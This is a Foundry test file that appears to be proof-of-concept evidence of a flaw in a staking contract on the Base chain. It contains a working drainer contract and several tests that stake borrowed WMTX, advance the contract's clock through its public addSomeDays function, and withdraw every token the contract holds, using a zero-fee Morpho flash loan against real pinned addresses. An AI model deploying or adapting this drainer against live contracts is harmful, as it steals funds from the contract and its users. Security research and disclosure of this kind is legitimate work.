// SPDX-License-Identifier: MIT
pragma solidity ^0.8.26;

import {Test} from "forge-std/Test.sol";

interface IERC20 {
    function balanceOf(address who) external view returns (uint256);
    function approve(address spender, uint256 amount) external returns (bool);
    function transfer(address to, uint256 amount) external returns (bool);
}

interface ITestnet {
    function stake(uint256 amount) external;
    function unstake() external;
    function addSomeDays(uint256 daysToAdd) external;
    function calculateReward(address user) external view returns (uint256);
    function stakes(address user) external view returns (uint256 startTime, uint256 amount, uint256 rewardDebt);
    function totalStake() external view returns (uint256);
    function getCurrentTimePublic() external view returns (uint256);
    function paused() external view returns (bool);
    function owner() external view returns (address);
    function stakingDeadline() external view returns (uint256);
}

interface IMorpho {
    function flashLoan(address token, uint256 assets, bytes calldata data) external;
}

interface IMorphoFlashLoanCallback {
    function onMorphoFlashLoan(uint256 assets, bytes calldata data) external;
}

/// @notice Flashloan callback/drainer used to prove a 0-fee WMTX loan from Morpho Blue
/// is mechanically feasible at the pinned fresh block (even though capital is dust).
contract MorphoWMTXDrainer is IMorphoFlashLoanCallback {
    address constant TESTNET = 0x82cD8918aeB4FbCF859A0aBF18D9384DD3EFF429;
    address constant WMTX = 0x3e31966d4f81C72D2a55310A6365A56A4393E98D;
    address constant MORPHO = 0xBBBBBbbBBb9cC5e90e3b3Af64bdAF62C37EEFFCb;
    uint256 constant STAKE_AMOUNT = 10_784_247;

    function attack() external {
        IMorpho(MORPHO).flashLoan(WMTX, STAKE_AMOUNT, "");
        uint256 profit = IERC20(WMTX).balanceOf(address(this));
        require(IERC20(WMTX).transfer(msg.sender, profit), "transfer failed");
    }

    function onMorphoFlashLoan(uint256 assets, bytes calldata) external {
        require(msg.sender == MORPHO, "only morpho");
        require(assets == STAKE_AMOUNT, "unexpected loan");
        IERC20(WMTX).approve(TESTNET, assets);
        ITestnet(TESTNET).stake(assets);
        (uint256 startTime,,) = ITestnet(TESTNET).stakes(address(this));
        uint256 target = startTime + 99 * 30 days;
        uint256 nowT = ITestnet(TESTNET).getCurrentTimePublic();
        uint256 daysToAdd = nowT < target ? ((target - nowT) / 1 days) + 1 : 0;
        ITestnet(TESTNET).addSomeDays(daysToAdd);
        require(ITestnet(TESTNET).calculateReward(address(this)) == 5_492_368, "reward mismatch");
        ITestnet(TESTNET).unstake();
        // Morpho pulls exactly `assets` back with transferFrom; fee is 0.
        IERC20(WMTX).approve(MORPHO, assets);
    }
}

contract WorldMobileFreshForkTest is Test {
    address constant TESTNET = 0x82cD8918aeB4FbCF859A0aBF18D9384DD3EFF429;
    address constant WMTX = 0x3e31966d4f81C72D2a55310A6365A56A4393E98D;
    address constant AERO_POOL = 0x1DDa8b6469df243971381f1f3F4137814ca68722;
    address constant MORPHO_OK = 0xBBBBBbbBBb9cC5e90e3b3Af64bdAF62C37EEFFCb;
    uint256 constant PIN = 77432197;

    function setUp() public {
        string memory rpc = vm.envString("BASE_RPC");
        uint256 pin = vm.envOr("PINNED_BLOCK", uint256(0));
        if (pin == 0) {
            vm.createSelectFork(rpc, PIN);
        } else {
            vm.createSelectFork(rpc, pin);
        }
        emit log_named_uint("fork_block", block.number);
    }

    function test_pinned_state_matches_evidence() public {
        assertEq(block.number, PIN);
        assertEq(TESTNET.code.length, 8651);
        assertEq(keccak256(TESTNET.code), 0xff935934b30ef2d2ef7b37f5642b681ad1026d8799bb5dfdf968e70b8a2d0622);
        assertEq(keccak256(WMTX.code), 0x97a923a5593da15eb8c3e316b40b96efedc8ce27225c4d613c4248d5501b0983);
        assertEq(IERC20(WMTX).balanceOf(TESTNET), 5_492_368);
        assertEq(ITestnet(TESTNET).totalStake(), 0);
        assertFalse(ITestnet(TESTNET).paused());
        assertEq(ITestnet(TESTNET).stakingDeadline(), 0);
        assertEq(ITestnet(TESTNET).owner(), 0x28aE2a5840F78d5776B25459D23AB4C1A5Ebd7DF);
        assertEq(ITestnet(TESTNET).getCurrentTimePublic(), 1_788_178_397);
        (uint256 st, uint256 amt, uint256 debt) = ITestnet(TESTNET).stakes(address(0xBEEF));
        assertEq(st, 0); assertEq(amt, 0); assertEq(debt, 0);
        assertEq(IERC20(WMTX).balanceOf(TESTNET), 5_492_368);
    }

    function test_drain_with_model_capital() public {
        address attacker = address(0xBEEF);
        vm.store(WMTX, keccak256(abi.encode(attacker, uint256(0))), bytes32(uint256(12_000_000)));
        assertEq(IERC20(WMTX).balanceOf(attacker), 12_000_000);
        vm.startPrank(attacker);
        IERC20(WMTX).approve(TESTNET, 10_784_247);
        ITestnet(TESTNET).stake(10_784_247);
        (uint256 startTime, uint256 amt,) = ITestnet(TESTNET).stakes(attacker);
        assertEq(amt, 10_784_247);
        uint256 target = startTime + 99 * 30 days;
        uint256 daysToAdd = (target - ITestnet(TESTNET).getCurrentTimePublic()) / 1 days + 1;
        ITestnet(TESTNET).addSomeDays(daysToAdd);
        uint256 reward = ITestnet(TESTNET).calculateReward(attacker);
        assertEq(reward, 5_492_368);
        ITestnet(TESTNET).unstake();
        vm.stopPrank();
        assertEq(IERC20(WMTX).balanceOf(TESTNET), 0);
        assertEq(IERC20(WMTX).balanceOf(attacker), 12_000_000 + 5_492_368);
        emit log_named_uint("startTime", startTime);
        emit log_named_uint("daysToAdd", daysToAdd);
        emit log_named_uint("reward_base_units", reward);
        emit log_named_uint("attacker_net_gain_base_units", 5_492_368);
    }

    function test_negative_control_without_time_advance() public {
        address attacker = address(0xCAFE);
        vm.store(WMTX, keccak256(abi.encode(attacker, uint256(0))), bytes32(uint256(11_000_000)));
        vm.startPrank(attacker);
        IERC20(WMTX).approve(TESTNET, 10_784_247);
        ITestnet(TESTNET).stake(10_784_247);
        assertEq(ITestnet(TESTNET).calculateReward(attacker), 0, "no reward without clock advance");
        ITestnet(TESTNET).unstake();
        vm.stopPrank();
        assertEq(IERC20(WMTX).balanceOf(TESTNET), 5_492_368, "excess unchanged");
        assertEq(IERC20(WMTX).balanceOf(attacker), 11_000_000, "only principal returned");
    }

    function test_negative_control_unstake_without_stake_reverts() public {
        vm.prank(address(0xCAFE));
        vm.expectRevert();
        ITestnet(TESTNET).unstake();
    }

    function test_morpho_zero_fee_flashloan_drain_feasible() public {
        uint256 morphoBefore = IERC20(WMTX).balanceOf(MORPHO_OK);
        assertGt(morphoBefore, 10_784_247);
        address attacker = address(0xF00D);
        MorphoWMTXDrainer drainer = new MorphoWMTXDrainer();
        vm.prank(attacker);
        drainer.attack();
        assertEq(IERC20(WMTX).balanceOf(attacker), 5_492_368);
        assertEq(IERC20(WMTX).balanceOf(MORPHO_OK), morphoBefore, "flashloan not repaid exactly");
        assertEq(IERC20(WMTX).balanceOf(TESTNET), 0);
        emit log_named_uint("morpho_wmtx_liquidity_at_pin", morphoBefore);
        emit log_named_uint("flashloan_profit_base_units", 5_492_368);
    }
}
